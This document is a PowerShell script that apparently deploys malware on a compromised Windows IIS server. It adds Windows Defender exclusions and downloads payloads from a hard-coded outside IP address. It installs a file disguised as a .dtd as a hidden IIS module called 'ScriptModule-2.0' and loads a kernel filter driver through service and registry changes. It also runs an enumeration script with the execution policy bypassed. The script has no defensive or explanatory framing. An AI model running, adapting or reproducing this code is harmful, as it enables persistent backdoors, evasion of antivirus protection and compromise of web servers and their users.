$ErrorActionPreference='Continue'
$log=New-Object System.Collections.ArrayList
function L($s){ [void]$log.Add([string]$s) }
function OneLine($s){ return (([string]$s) -replace '\s+',' ').Trim() }
function Get-HttpCode([string]$u) {
  try {
    $req=[System.Net.HttpWebRequest]::Create($u); $req.Method='GET'; $req.Timeout=8000; $req.ReadWriteTimeout=8000
    $req.UserAgent='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
    $resp=$req.GetResponse(); $c=[int]$resp.StatusCode; $resp.Close(); return $c
  } catch { if ($_.Exception.Response) { try { return [int]$_.Exception.Response.StatusCode } catch { return -2 } } return -1 }
}
$appcmd="$env:windir\System32\inetsrv\appcmd.exe"
$cfg='C:\Windows\System32\inetsrv\config\applicationHost.config'
$bak='C:\ProgramData\Microsoft\Windows\WpnSvc\applicationHost.config.bak'
$drm='C:\ProgramData\Microsoft\DRM'
$pool='DefaultAppPool'
$base='http://182.16.104.130:18099'
$stage='C:\Users\Public\st355'
L ("WHOAMI=" + (OneLine (& whoami.exe 2>&1)))
L ("HTTP_BEFORE=" + (Get-HttpCode 'http://127.0.0.1/'))
$pool32 = OneLine (& $appcmd list apppool $pool /text:enable32BitAppOnWin64 2>&1)
L ("POOL32=" + $pool32)
try { $mp=Get-MpPreference -ErrorAction Stop; L ("MP_EXCL=" + (($mp.ExclusionPath) -join ';')) } catch { L ("MPERR=" + $_.Exception.Message) }
try { $ms=Get-MpComputerStatus -ErrorAction Stop; L ("MP_RTP=" + $ms.RealTimeProtectionEnabled) } catch { L ("MPSTERR=" + $_.Exception.Message) }
try { Add-MpPreference -ExclusionPath $drm -ErrorAction Stop; Add-MpPreference -ExclusionPath $stage -ErrorAction Stop; L "EXCL_SET=1" } catch { L ("EXCLERR=" + $_.Exception.Message) }
New-Item -ItemType Directory -Force -Path $drm | Out-Null
New-Item -ItemType Directory -Force -Path $stage | Out-Null
foreach ($f in @('xwizard32.dtd','xwizard64.dtd','npsvcflt.sys','CcProtect.ccf','enum_iis_domains.ps1')) {
  try { $dst="$stage\$f"; (New-Object System.Net.WebClient).DownloadFile("$base/$f", $dst); L ("DL_" + $f + "=" + (Get-Item $dst).Length) } catch { L ("DLFAIL_" + $f + "=" + $_.Exception.Message) }
}
Start-Sleep -Milliseconds 800
foreach ($f in @('xwizard32.dtd','xwizard64.dtd')) { L ("STAGE_EXISTS_" + $f + "=" + (Test-Path "$stage\$f")) }
$src32="$stage\xwizard32.dtd"; if (-not (Test-Path $src32)) { $src32=$stage+'\xwizard64.dtd' }
foreach ($pair in @(@('xwizard32.dtd',"$drm\xwizard32.dtd"),@('xwizard64.dtd',"$drm\xwizard64.dtd"))) {
  $s="$stage\$($pair[0])"
  if (Test-Path $s) { try { Copy-Item -LiteralPath $s -Destination $pair[1] -Force -ErrorAction Stop; L ("COPYOK=" + $pair[0]) } catch { L ("COPYFAIL=" + $pair[0] + " " + $_.Exception.Message) } }
}
L ("DRM_FILES=" + (Test-Path "$drm\xwizard32.dtd") + "," + (Test-Path "$drm\xwizard64.dtd"))
$dtd = if ($pool32 -match 'true') { "$drm\xwizard32.dtd" } else { "$drm\xwizard64.dtd" }
L ("DTD=" + $dtd + " EXISTS=" + (Test-Path $dtd))
try { Copy-Item -LiteralPath $cfg -Destination $bak -Force -ErrorAction Stop; L ("BAK=" + (Test-Path $bak)) } catch { L ("BAKERR=" + $_.Exception.Message) }
$mb = OneLine (& $appcmd list module /name:ScriptModule-2.0 2>&1)
L ("MOD_BEFORE=" + $mb)
if ($mb -notmatch 'ScriptModule-2\.0') {
  $r = OneLine (& $appcmd install module /name:ScriptModule-2.0 "/image:$dtd" /add:true 2>&1)
  L ("INSTALL_OUT=" + $r)
} else { L "INSTALL_OUT=already-present" }
$ma = OneLine (& $appcmd list module /name:ScriptModule-2.0 2>&1)
L ("MOD_AFTER=" + $ma)
$hasMod = ($ma -match 'ScriptModule-2\.0')
$r2 = OneLine (& $appcmd recycle apppool "/apppool.name:$pool" 2>&1)
L ("RECYCLE_OUT=" + $r2)
Start-Sleep -Seconds 2
$code = Get-HttpCode 'http://127.0.0.1/'
L ("HTTP_AFTER=" + $code)
if ($hasMod -and $code -eq 200) { L "IIS_MODULE_OK=1" }
else {
  Start-Sleep -Seconds 3
  $code = Get-HttpCode 'http://127.0.0.1/'
  L ("HTTP_RETRY=" + $code)
  if ($hasMod -and $code -eq 200) { L "IIS_MODULE_OK=1" }
  else {
    L "IIS_MODULE_ROLLBACK=1"
    $rb = OneLine (& $appcmd uninstall module ScriptModule-2.0 2>&1)
    L ("ROLLBACK_OUT=" + $rb)
    try { Copy-Item -LiteralPath $bak -Destination $cfg -Force -ErrorAction Stop } catch { L ("RBCOPYERR=" + $_.Exception.Message) }
    & $appcmd recycle apppool "/apppool.name:$pool" | Out-Null
    Start-Sleep -Seconds 2
    L ("HTTP_RB=" + (Get-HttpCode 'http://127.0.0.1/'))
    & $appcmd start apppool "/apppool.name:$pool" | Out-Null
    Start-Sleep -Seconds 1
    L ("HTTP_RB2=" + (Get-HttpCode 'http://127.0.0.1/'))
    L "IIS_MODULE_OK=0"
  }
}
$flt = (& fltmc.exe filters 2>&1 | Out-String)
L ("DRIVER_BEFORE=" + ($flt -match 'npsvcflt'))
if ($flt -notmatch 'npsvcflt') {
  foreach ($pair in @(@('npsvcflt.sys','C:\Windows\System32\Drivers\npsvcflt.sys'),@('CcProtect.ccf','C:\Windows\CcProtect.ccf'))) {
    $s="$stage\$($pair[0])"; if (Test-Path $s) { try { Copy-Item -LiteralPath $s -Destination $pair[1] -Force -ErrorAction Stop } catch { L ("DRVCOPYFAIL=" + $pair[0] + " " + $_.Exception.Message) } }
  }
  $scOut = OneLine (& cmd.exe /c 'sc create npsvcflt type= kernel binPath= "C:\Windows\System32\Drivers\npsvcflt.sys"' 2>&1)
  L ("SC_CREATE=" + $scOut)
  & sc.exe config npsvcflt depend= FltMgr | Out-Null
  & sc.exe config npsvcflt start= system | Out-Null
  & cmd.exe /c 'reg add "HKLM\SYSTEM\CurrentControlSet\Services\npsvcflt\Instances" /v DefaultInstance /t REG_SZ /d "npsvcflt Instance" /f' | Out-Null
  & cmd.exe /c 'reg add "HKLM\SYSTEM\CurrentControlSet\Services\npsvcflt\Instances\npsvcflt Instance" /v Altitude /t REG_SZ /d "385000" /f' | Out-Null
  & cmd.exe /c 'reg add "HKLM\SYSTEM\CurrentControlSet\Services\npsvcflt\Instances\npsvcflt Instance" /v Flags /t REG_DWORD /d 0 /f' | Out-Null
  L ("SC_START=" + (OneLine (& sc.exe start npsvcflt 2>&1 | Out-String)))
  Start-Sleep -Seconds 1
  $flt = (& fltmc.exe filters 2>&1 | Out-String)
}
L ("DRIVER_OK=" + ($flt -match 'npsvcflt'))
L ("FLTMC_LINE=" + (OneLine (($flt -split "`r?`n" | Where-Object { $_ -match 'npsvcflt' }) -join ' | ')))
L "--- ENUM ---"
$enumOut = (& powershell.exe -NoP -ExecutionPolicy Bypass -File "$stage\enum_iis_domains.ps1" 2>&1 | Out-String)
L $enumOut
L "--- END_ENUM ---"
L ("HTTP_FINAL=" + (Get-HttpCode 'http://127.0.0.1/'))
try { [System.IO.File]::WriteAllText('C:\Users\Public\p355_out.txt', ($log -join "`r`n"), [System.Text.Encoding]::UTF8) } catch {}
